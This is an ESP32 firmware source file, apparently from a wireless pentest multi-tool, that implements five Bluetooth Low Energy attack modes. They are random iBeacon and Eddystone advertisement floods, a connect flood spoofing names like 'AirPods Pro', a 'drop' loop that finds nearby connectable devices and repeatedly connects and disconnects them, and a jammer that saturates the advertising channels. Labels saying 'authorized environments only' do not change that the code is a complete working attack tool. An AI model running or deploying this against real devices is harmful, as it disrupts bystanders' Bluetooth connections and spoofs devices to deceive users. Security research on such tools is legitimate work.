#include "mod_ble_extra.h"

#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#include "esp_err.h"
#include "esp_random.h"
#include "esp_timer.h"
#include "freertos/FreeRTOS.h"
#include "freertos/task.h"

#include "nimble/nimble_port.h"
#include "nimble/nimble_port_freertos.h"
#include "host/ble_hs.h"
#include "host/util/util.h"

#include "chimera_radio.h"
#include "chimera_settings.h"
#include "mod_ble_scan.h"
#include "sysmon.h"

#define EXTRA_TASK_STACK 4096
#define EXTRA_TASK_PRIO  5

static portMUX_TYPE s_lock = portMUX_INITIALIZER_UNLOCKED;
static bool s_busy = false;
static volatile bool s_cancel = false;
static volatile int s_active_mode = -1;
static TaskHandle_t s_task = NULL;
static uint16_t s_secs = 30;
static mod_ble_extra_status_t s_st[MOD_BLE_EXTRA_MODE_COUNT];
static const char *const TOOL_NAMES[MOD_BLE_EXTRA_MODE_COUNT] = {
    "ble.ibeacon", "ble.eddystone", "ble.connectflood", "ble.drop", "ble.jammer",
};

/* connectflood 状态（由 NimBLE host 任务回调更新） */
static volatile bool s_conn_active = false;
static volatile bool s_adv_done = false;
static uint16_t s_conn_handle = 0;

/* ble.drop 状态 */
typedef struct {
    uint8_t val[6];
    uint8_t type;
} drop_target_t;
static drop_target_t s_drop_targets[8];
static volatile int s_drop_count = 0;
static volatile bool s_drop_conn_active = false;
static volatile bool s_drop_conn_done = false;
static volatile uint16_t s_drop_conn = 0;

/*
 * 等待 GAP 回调翻转标志（5ms 轮询）。回调运行在 NimBLE host 任务里，所以这里
 * 必须持续让出 CPU；s_cancel 置位时立即返回，保证 stop 不被慢连接拖住。
 * 注意：conn_handle == 0 是合法句柄，判断是否连接要看 *_active 标志而不是句柄为 0。
 */
static bool wait_flag(volatile bool *flag, bool want, uint32_t timeout_ms)
{
    int64_t deadline_us = esp_timer_get_time() + (int64_t)timeout_ms * 1000LL;
    while (*flag != want && !s_cancel && esp_timer_get_time() < deadline_us) {
        vTaskDelay(pdMS_TO_TICKS(5));
    }
    return *flag == want;
}

static void extra_stats_print(int mode, const char *owner)
{
    mod_ble_extra_status_t snap;
    portENTER_CRITICAL(&s_lock);
    snap = s_st[mode];
    portEXIT_CRITICAL(&s_lock);
    printf("EVT:%s.stat:{\"sent\":%lu,\"errors\":%lu,\"events\":%lu}\n", owner,
           (unsigned long)snap.sent, (unsigned long)snap.errors, (unsigned long)snap.events);
}

void mod_ble_extra_configure(mod_ble_extra_mode_t mode, uint16_t secs)
{
    if ((int)mode < 0 || mode >= MOD_BLE_EXTRA_MODE_COUNT) {
        return;
    }
    if (secs > 3600) {
        secs = 3600;
    }
    portENTER_CRITICAL(&s_lock);
    s_secs = secs;
    s_st[mode].secs = secs;
    portEXIT_CRITICAL(&s_lock);
}

void mod_ble_extra_get_status(mod_ble_extra_mode_t mode, mod_ble_extra_status_t *out)
{
    if (out == NULL || (int)mode < 0 || mode >= MOD_BLE_EXTRA_MODE_COUNT) {
        return;
    }
    portENTER_CRITICAL(&s_lock);
    *out = s_st[mode];
    portEXIT_CRITICAL(&s_lock);
}

static int extra_gap_event(struct ble_gap_event *event, void *arg)
{
    (void)arg;
    if (event->type == BLE_GAP_EVENT_CONNECT) {
        if (event->connect.status == 0) {
            s_conn_handle = event->connect.conn_handle;
            s_conn_active = true;
            int m = s_active_mode;
            if (m >= 0 && m < MOD_BLE_EXTRA_MODE_COUNT) {
                portENTER_CRITICAL(&s_lock);
                s_st[m].events++;
                portEXIT_CRITICAL(&s_lock);
            }
        } else {
            s_adv_done = true;
        }
    } else if (event->type == BLE_GAP_EVENT_DISCONNECT) {
        s_conn_active = false;
    } else if (event->type == BLE_GAP_EVENT_ADV_COMPLETE) {
        s_adv_done = true;
    }
    return 0;
}

static size_t build_ibeacon(uint8_t *p, size_t cap)
{
    /* Apple iBeacon：company 0x004C, type 0x02, len 0x15 */
    if (cap < 25) {
        return 0;
    }
    p[0] = 0x4C; p[1] = 0x00;
    p[2] = 0x02; p[3] = 0x15;
    for (int i = 4; i < 20; i++) {
        p[i] = (uint8_t)(esp_random() & 0xffu);
    }
    p[20] = (uint8_t)(esp_random() & 0xffu); /* major hi */
    p[21] = (uint8_t)(esp_random() & 0xffu); /* major lo */
    p[22] = (uint8_t)(esp_random() & 0xffu); /* minor hi */
    p[23] = (uint8_t)(esp_random() & 0xffu); /* minor lo */
    p[24] = 0xC5;                            /* calibrated TX power -59 dBm */
    return 25;
}

static size_t build_eddystone(uint8_t *sd, size_t cap)
{
    /* Eddystone-URL 服务数据（UUID 0xFEAA 之后部分）: frame type 0x10, tx 0xEE, scheme, url */
    static const char alpha[] = "abcdefghijklmnopqrstuvwxyz0123456789";
    static const uint8_t schemes[3] = { 0x02, 0x03, 0x04 }; /* http://, https://www., https:// */
    if (cap < 20) {
        return 0;
    }
    sd[0] = 0x10;
    sd[1] = 0xEE;
    sd[2] = schemes[esp_random() % 3u];
    int n = 5 + (int)(esp_random() % 6u); /* 5..10 随机字符 */
    for (int i = 0; i < n; i++) {
        sd[3 + i] = (uint8_t)alpha[esp_random() % (sizeof(alpha) - 1)];
    }
    int o = 3 + n;
    sd[o++] = '.';
    sd[o++] = 'c';
    sd[o++] = 'o';
    sd[o++] = 'm';
    return (size_t)o;
}

static int drop_disc_cb(struct ble_gap_event *event, void *arg)
{
    (void)arg;
    if (event->type == BLE_GAP_EVENT_DISC) {
        const struct ble_gap_disc_desc *d = &event->disc;
        /* 只记录可连接广播：ADV_IND(0) / ADV_DIRECT_IND(1) */
        if (d->event_type != 0x00 && d->event_type != 0x01) {
            return 0;
        }
        for (int i = 0; i < s_drop_count; i++) {
            if (memcmp(s_drop_targets[i].val, d->addr.val, 6) == 0 &&
                s_drop_targets[i].type == d->addr.type) {
                return 0;
            }
        }
        if (s_drop_count < 8) {
            memcpy(s_drop_targets[s_drop_count].val, d->addr.val, 6);
            s_drop_targets[s_drop_count].type = d->addr.type;
            s_drop_count++;
        }
    }
    return 0;
}

static int drop_conn_cb(struct ble_gap_event *event, void *arg)
{
    (void)arg;
    if (event->type == BLE_GAP_EVENT_CONNECT) {
        s_drop_conn_done = true;
        if (event->connect.status == 0) {
            s_drop_conn = event->connect.conn_handle;
            s_drop_conn_active = true;
        }
    } else if (event->type == BLE_GAP_EVENT_DISCONNECT) {
        s_drop_conn_active = false;
    }
    return 0;
}

/* ble.drop：发现可连接设备 → 连接 → 约 150ms 后主动断开 → 下一个目标，循环 */
static bool drop_flood_loop(uint8_t own_addr_type, uint16_t secs)
{
    int64_t end_us = secs ? (esp_timer_get_time() + (int64_t)secs * 1000000LL) : 0;
    int idx = 0;
    bool disc_on = false;

    struct ble_gap_disc_params dp;
    memset(&dp, 0, sizeof(dp));
    dp.passive = 1;
    dp.itvl = 0x0010;   /* 10ms */
    dp.window = 0x0010;

    struct ble_gap_conn_params cp;
    memset(&cp, 0, sizeof(cp));
    cp.scan_itvl = 0x0010;
    cp.scan_window = 0x0010;
    cp.itvl_min = 0x0018; /* 30ms */
    cp.itvl_max = 0x0028; /* 50ms */
    cp.latency = 0;
    cp.supervision_timeout = 0x0100; /* 2.56s */

    while (!s_cancel && (end_us == 0 || esp_timer_get_time() < end_us)) {
        /* 热保护（v0.13.4）：>=90°C 停止 drop 循环；>=80°C 只延长每次空闲等待，不改变扫描/连接流程 */
        sysmon_thermal_action_t th = sysmon_thermal_guard(NULL);
        if (th == SYSMON_THERMAL_STOP) {
            goto out;
        }
        if (s_drop_count == 0) {
            if (!disc_on) {
                int rc = ble_gap_disc(own_addr_type, BLE_HS_FOREVER, &dp, drop_disc_cb, NULL);
                if (rc == 0) {
                    disc_on = true;
                } else {
                    portENTER_CRITICAL(&s_lock);
                    s_st[MOD_BLE_EXTRA_DROP].errors++;
                    portEXIT_CRITICAL(&s_lock);
                    vTaskDelay(pdMS_TO_TICKS(200));
                }
            }
            vTaskDelay(pdMS_TO_TICKS(100 * ((th == SYSMON_THERMAL_THROTTLE) ? 4 : 1)));
            continue;
        }
        if (disc_on) {
            (void)ble_gap_disc_cancel();
            disc_on = false;
            vTaskDelay(pdMS_TO_TICKS(20));
        }
        int ti = idx % s_drop_count;
        ble_addr_t addr;
        addr.type = s_drop_targets[ti].type;
        memcpy(addr.val, s_drop_targets[ti].val, 6);
        idx++;
        s_drop_conn_active = false;
        s_drop_conn_done = false;
        s_drop_conn = 0;
        int rc = ble_gap_connect(own_addr_type, &addr, 2500, &cp, drop_conn_cb, NULL);
        if (rc == 0) {
            /*
             * 等到 CONNECT 回调给出成功/失败结论（最多 3s），不再固定睡 150ms 就重试。
             * 旧实现会在连接过程还没结束时再次 ble_gap_connect，反复拿到 BLE_HS_EALREADY
             * 并把 errors 刷高；而且 h==0 被当成“没有连接”，conn_handle 0 永远不会被断开。
             */
            int64_t deadline_us = esp_timer_get_time() + 3000000LL;
            while (!s_drop_conn_done && !s_cancel && esp_timer_get_time() < deadline_us) {
                if (end_us != 0 && esp_timer_get_time() >= end_us) {
                    break;
                }
                vTaskDelay(pdMS_TO_TICKS(10));
            }
            if (s_cancel) {
                break;
            }
            /* 运行时长已到：取消仍在进行的连接过程，别让 2.5s connect 超时把 2s 的任务拖到 ~4s */
            if (!s_drop_conn_done && end_us != 0 && esp_timer_get_time() >= end_us) {
                (void)ble_gap_conn_cancel();
                break;
            }
            if (!s_drop_conn_done) {
                (void)ble_gap_conn_cancel();
                portENTER_CRITICAL(&s_lock);
                s_st[MOD_BLE_EXTRA_DROP].errors++;
                portEXIT_CRITICAL(&s_lock);
                vTaskDelay(pdMS_TO_TICKS(20));
                continue;
            }
            if (s_drop_conn_active) {
                portENTER_CRITICAL(&s_lock);
                s_st[MOD_BLE_EXTRA_DROP].sent++;
                s_st[MOD_BLE_EXTRA_DROP].events++;
                portEXIT_CRITICAL(&s_lock);
                vTaskDelay(pdMS_TO_TICKS(150));
                uint16_t h = s_drop_conn;
                if (ble_gap_terminate(h, BLE_ERR_REM_USER_CONN_TERM) == 0) {
                    (void)wait_flag(&s_drop_conn_active, false, 500);
                } else {
                    s_drop_conn_active = false;
                }
                vTaskDelay(pdMS_TO_TICKS(20));
            } else {
                /* 连接尝试失败（对端不可达/拒绝） */
                portENTER_CRITICAL(&s_lock);
                s_st[MOD_BLE_EXTRA_DROP].errors++;
                portEXIT_CRITICAL(&s_lock);
                vTaskDelay(pdMS_TO_TICKS(20));
            }
        } else {
            portENTER_CRITICAL(&s_lock);
            s_st[MOD_BLE_EXTRA_DROP].errors++;
            portEXIT_CRITICAL(&s_lock);
            vTaskDelay(pdMS_TO_TICKS(50));
        }
    }
    if (disc_on) {
        (void)ble_gap_disc_cancel();
    }
    if (s_drop_conn_active) {
        uint16_t h = s_drop_conn;
        (void)ble_gap_terminate(h, BLE_ERR_REM_USER_CONN_TERM);
        (void)wait_flag(&s_drop_conn_active, false, 300);
    }
    s_drop_conn_active = false;
    return false;

out:
    if (disc_on) {
        (void)ble_gap_disc_cancel();
    }
    if (s_drop_conn_active) {
        (void)ble_gap_terminate(s_drop_conn, BLE_ERR_REM_USER_CONN_TERM);
        (void)wait_flag(&s_drop_conn_active, false, 300);
        s_drop_conn_active = false;
    }
    return true;
}

static void extra_task(void *arg)
{
    (void)arg;
    int mode = s_active_mode;
    if (mode < 0 || mode >= MOD_BLE_EXTRA_MODE_COUNT) {
        vTaskDelete(NULL);
        return;
    }
    const char *owner = TOOL_NAMES[mode];

    /* 等 NimBLE host 同步（首次调用 mod_ble_ensure_init 会初始化 host） */
    int waited = 0;
    while (!ble_hs_synced()) {
        vTaskDelay(pdMS_TO_TICKS(50));
        waited += 50;
    if (s_cancel || waited > 8000) {
            goto fail;
        }
    }

    bool thermal_stop = false; /* drop 模式直接 goto finish 时也必须已初始化 */
    uint8_t own_addr_type = 0;
    int rc = ble_hs_util_ensure_addr(0);
    if (rc == 0) {
        rc = ble_hs_id_infer_auto(0, &own_addr_type);
    }
    if (rc != 0) {
        goto fail;
    }

    if (mode == MOD_BLE_EXTRA_DROP) {
        thermal_stop = drop_flood_loop(own_addr_type, s_secs);
        goto finish;
    }

    struct ble_gap_adv_params adv;
    memset(&adv, 0, sizeof(adv));
    if (mode == MOD_BLE_EXTRA_CONNECT) {
        adv.conn_mode = BLE_GAP_CONN_MODE_UND;
        adv.disc_mode = BLE_GAP_DISC_MODE_GEN;
    } else {
        adv.conn_mode = BLE_GAP_CONN_MODE_NON;
        adv.disc_mode = BLE_GAP_DISC_MODE_NON;
    }
    adv.itvl_min = 0x0020;
    adv.itvl_max = (mode == MOD_BLE_EXTRA_JAMMER) ? 0x0020 : 0x0030;

    chimera_settings_t sc;
    chimera_settings_load(&sc);
    uint16_t spam_ms = (sc.ble_spam_ms >= 10 && sc.ble_spam_ms <= 1000) ? sc.ble_spam_ms : 100;

    int64_t end_us = s_secs ? (esp_timer_get_time() + (int64_t)s_secs * 1000000LL) : 0;
    bool adv_on = false;
    s_adv_done = false;

    static const char *const names[] = {
        "AirPods Pro", "AirPods", "Galaxy Buds3", "JBL Flip 6", "Mi Band 8",
        "Redmi Buds 5", "FreeBuds 6i", "Smart Watch", "SoundCore 3", "BLE Keyboard",
        "Car Multimedia", "Pixel Buds",
    };
    uint8_t payload[32];
    char dev_name[26];

    while (!s_cancel && (end_us == 0 || esp_timer_get_time() < end_us)) {
        /* 热保护（v0.13.2）：>=80°C 间隔 x4 降速，>=90°C 中止广播任务 */
        sysmon_thermal_action_t th = sysmon_thermal_guard(NULL);
        if (th == SYSMON_THERMAL_STOP) {
            thermal_stop = true;
            break;
        }
        /* connectflood：如果被连上了，立刻断开，继续广播 */
        if (mode == MOD_BLE_EXTRA_CONNECT && s_conn_active) {
            /*
             * 等 DISCONNECT 回调把 s_conn_active 清掉再继续。旧实现 terminate 后立刻
             * 把标志清 false 并睡 30ms 就重新 ble_gap_adv_start，断开流程还没完成时
             * 广播启动会失败（errors 增长）或广播状态与连接状态错位。
             */
            if (ble_gap_terminate(s_conn_handle, BLE_ERR_REM_USER_CONN_TERM) == 0) {
                (void)wait_flag(&s_conn_active, false, 500);
            } else {
                s_conn_active = false;
            }
            continue;
        }
        if (adv_on && s_adv_done) {
            (void)ble_gap_adv_stop();
            adv_on = false;
            s_adv_done = false;
        }
        if (adv_on) {
            (void)ble_gap_adv_stop();
            adv_on = false;
        }

        struct ble_hs_adv_fields fields;
        memset(&fields, 0, sizeof(fields));
        fields.flags = BLE_HS_ADV_F_DISC_GEN | BLE_HS_ADV_F_BREDR_UNSUP;

        if (mode == MOD_BLE_EXTRA_IBEACON) {
            size_t plen = build_ibeacon(payload, sizeof(payload));
            fields.flags = 0; /* iBeacon 通常不带 Flags */
            fields.mfg_data = payload;
            fields.mfg_data_len = (uint8_t)plen;
        } else if (mode == MOD_BLE_EXTRA_EDDYSTONE) {
            static ble_uuid16_t uuid = BLE_UUID16_INIT(0xFEAA);
            size_t slen = build_eddystone(payload, sizeof(payload));
            fields.uuids16 = &uuid;
            fields.num_uuids16 = 1;
            fields.uuids16_is_complete = 1;
            fields.svc_data_uuid16 = payload;
            fields.svc_data_uuid16_len = (uint8_t)slen;
        } else if (mode == MOD_BLE_EXTRA_JAMMER) {
            /* 随机 25 字节厂商负载，最小 20ms 间隔持续广播，占满 37/38/39 广播信道 */
            uint8_t jam[26];
            jam[0] = (uint8_t)(esp_random() & 0xffu);
            jam[1] = (uint8_t)(esp_random() & 0xffu);
            for (int i = 2; i < 26; i++) {
                jam[i] = (uint8_t)(esp_random() & 0xffu);
            }
            fields.mfg_data = jam;
            fields.mfg_data_len = sizeof(jam);
        } else {
            int ni = (int)(esp_random() % (sizeof(names) / sizeof(names[0])));
            snprintf(dev_name, sizeof(dev_name), "%s-%02X", names[ni], (unsigned)(esp_random() & 0xffu));
            fields.name = (const uint8_t *)dev_name;
            fields.name_len = (uint8_t)strlen(dev_name);
            fields.name_is_complete = 1;
        }

        int r = ble_gap_adv_set_fields(&fields);
        if (r == 0) {
            /* connectflood 传入的回调会收到 CONNECT 事件 */
            r = ble_gap_adv_start(own_addr_type, NULL, BLE_HS_FOREVER, &adv, extra_gap_event, NULL);
            if (r == 0) {
                adv_on = true;
                portENTER_CRITICAL(&s_lock);
                s_st[mode].sent++;
                portEXIT_CRITICAL(&s_lock);
            } else {
                portENTER_CRITICAL(&s_lock);
                s_st[mode].errors++;
                portEXIT_CRITICAL(&s_lock);
            }
        } else {
            portENTER_CRITICAL(&s_lock);
            s_st[mode].errors++;
            portEXIT_CRITICAL(&s_lock);
        }
        uint16_t base_ms = (mode == MOD_BLE_EXTRA_JAMMER) ? 20 : spam_ms;
        vTaskDelay(pdMS_TO_TICKS(base_ms * ((th == SYSMON_THERMAL_THROTTLE) ? 4 : 1)));
    }

    if (adv_on) {
        (void)ble_gap_adv_stop();
    }
    if (s_conn_active) {
        (void)ble_gap_terminate(s_conn_handle, BLE_ERR_REM_USER_CONN_TERM);
        (void)wait_flag(&s_conn_active, false, 300);
        s_conn_active = false;
    }
finish:
    {
        if (thermal_stop) {
            printf("EVT:%s.thermal:{\"state\":\"stopped\"}\n", owner);
        }
        bool cancelled = s_cancel || thermal_stop;
        extra_stats_print(mode, owner);
        portENTER_CRITICAL(&s_lock);
        s_st[mode].running = false;
        s_st[mode].done = true;
        s_cancel = false;
        portEXIT_CRITICAL(&s_lock);
        printf("EVT:task.state:{\"tool\":\"%s\",\"state\":\"%s\"}\n", owner,
               cancelled ? "cancelled" : "done");
    }
    chimera_radio_release(owner);
    portENTER_CRITICAL(&s_lock);
    s_busy = false;
    s_task = NULL;
    s_active_mode = -1;
    portEXIT_CRITICAL(&s_lock);
    vTaskDelete(NULL);
    return;

fail:
    extra_stats_print(mode, owner);
    portENTER_CRITICAL(&s_lock);
    s_st[mode].running = false;
    s_st[mode].done = true;
    s_cancel = false;
    portEXIT_CRITICAL(&s_lock);
    printf("EVT:task.state:{\"tool\":\"%s\",\"state\":\"error\"}\n", owner);
    chimera_radio_release(owner);
    portENTER_CRITICAL(&s_lock);
    s_busy = false;
    s_active_mode = -1;
    s_task = NULL;
    portEXIT_CRITICAL(&s_lock);
    vTaskDelete(NULL);
}

esp_err_t mod_ble_extra_start(mod_ble_extra_mode_t mode)
{
    if ((int)mode < 0 || mode >= MOD_BLE_EXTRA_MODE_COUNT) {
        return ESP_ERR_INVALID_ARG;
    }
    if (s_busy) {
        return ESP_ERR_INVALID_STATE;
    }
    esp_err_t err = mod_ble_ensure_init();
    if (err != ESP_OK) {
        return err;
    }
    const char *owner = TOOL_NAMES[mode];
    if (!chimera_radio_claim(owner)) {
        return ESP_ERR_INVALID_STATE;
    }

    portENTER_CRITICAL(&s_lock);
    if (s_busy) {
        portEXIT_CRITICAL(&s_lock);
        return ESP_ERR_INVALID_STATE;
    }
    memset(&s_st[mode], 0, sizeof(s_st[mode]));
    s_st[mode].running = true;
    s_st[mode].done = false;
    s_st[mode].secs = s_secs;
    s_busy = true;
    s_cancel = false;
    portEXIT_CRITICAL(&s_lock);

    s_conn_active = false;
    s_adv_done = false;
    if (mode == MOD_BLE_EXTRA_DROP) {
        s_drop_count = 0;
        s_drop_conn_active = false;
        s_drop_conn_done = false;
    }
    s_active_mode = (int)mode;
    if (xTaskCreate(extra_task, "ble_extra", EXTRA_TASK_STACK, NULL, EXTRA_TASK_PRIO, &s_task) != pdPASS) {
        portENTER_CRITICAL(&s_lock);
        s_busy = false;
        s_active_mode = -1;
        s_st[mode].running = false;
        portEXIT_CRITICAL(&s_lock);
        chimera_radio_release(owner);
        return ESP_ERR_NO_MEM;
    }
    return ESP_OK;
}

esp_err_t mod_ble_extra_stop(void)
{
    if (!s_busy) {
        return ESP_OK;
    }
    s_cancel = true;
    return ESP_OK;
}

/* ---------------- CLI 工具包装 ---------------- */

static esp_err_t extra_run_common(int argc, char **argv, mod_ble_extra_mode_t mode, const char *usage)
{
    if (argc >= 1 && argv[0][0] >= '0' && argv[0][0] <= '9') {
        long secs = strtol(argv[0], NULL, 10);
        if (secs < 0 || secs > 3600) {
            printf("usage: %s\n", usage);
            return ESP_ERR_INVALID_ARG;
        }
        mod_ble_extra_configure(mode, (uint16_t)secs);
    }
    return mod_ble_extra_start(mode);
}

static esp_err_t ibeacon_run(int argc, char **argv)
{
    return extra_run_common(argc, argv, MOD_BLE_EXTRA_IBEACON, "run ble.ibeacon [secs] --authorized");
}

static esp_err_t eddystone_run(int argc, char **argv)
{
    return extra_run_common(argc, argv, MOD_BLE_EXTRA_EDDYSTONE, "run ble.eddystone [secs] --authorized");
}

static esp_err_t connectflood_run(int argc, char **argv)
{
    return extra_run_common(argc, argv, MOD_BLE_EXTRA_CONNECT, "run ble.connectflood [secs] --authorized");
}

static esp_err_t drop_run(int argc, char **argv)
{
    return extra_run_common(argc, argv, MOD_BLE_EXTRA_DROP, "run ble.drop [secs] --authorized");
}

static esp_err_t jammer_run(int argc, char **argv)
{
    return extra_run_common(argc, argv, MOD_BLE_EXTRA_JAMMER, "run ble.jammer [secs] --authorized");
}

static esp_err_t extra_status(char *out, size_t out_len)
{
    const char *state = s_busy ? (s_cancel ? "stopping" : "running") : "idle";
    snprintf(out, out_len, "%s", state);
    return ESP_OK;
}

const chimera_tool_t chimera_tool_ble_ibeacon = {
    .name = "ble.ibeacon",
    .summary = "iBeacon 泛洪（随机 UUID/major/minor 广播，仅授权环境）",
    .category = CHIMERA_CAT_BLE,
    .caps = CHIMERA_CAP_BLE | CHIMERA_CAP_ACTIVE,
    .run = ibeacon_run,
    .stop = mod_ble_extra_stop,
    .status = extra_status,
};

const chimera_tool_t chimera_tool_ble_eddystone = {
    .name = "ble.eddystone",
    .summary = "Eddystone-URL 泛洪（随机短链接信标广播，仅授权环境）",
    .category = CHIMERA_CAT_BLE,
    .caps = CHIMERA_CAP_BLE | CHIMERA_CAP_ACTIVE,
    .run = eddystone_run,
    .stop = mod_ble_extra_stop,
    .status = extra_status,
};

const chimera_tool_t chimera_tool_ble_connectflood = {
    .name = "ble.connectflood",
    .summary = "BLE 可连接广播风暴（模拟耳机/手环等设备名，连接后立即断开，仅授权环境）",
    .category = CHIMERA_CAT_BLE,
    .caps = CHIMERA_CAP_BLE | CHIMERA_CAP_ACTIVE,
    .run = connectflood_run,
    .stop = mod_ble_extra_stop,
    .status = extra_status,
};

const chimera_tool_t chimera_tool_ble_drop = {
    .name = "ble.drop",
    .summary = "BLE 连接打断（自动发现可连接设备 → 连接 → 立即断开，循环，仅授权环境）",
    .category = CHIMERA_CAT_BLE,
    .caps = CHIMERA_CAP_BLE | CHIMERA_CAP_ACTIVE,
    .run = drop_run,
    .stop = mod_ble_extra_stop,
    .status = extra_status,
};

const chimera_tool_t chimera_tool_ble_jammer = {
    .name = "ble.jammer",
    .summary = "BLE 广播阻塞（20ms 最小间隔持续随机广播，占满 37/38/39 信道，仅授权环境）",
    .category = CHIMERA_CAT_BLE,
    .caps = CHIMERA_CAP_BLE | CHIMERA_CAP_ACTIVE,
    .run = jammer_run,
    .stop = mod_ble_extra_stop,
    .status = extra_status,
};
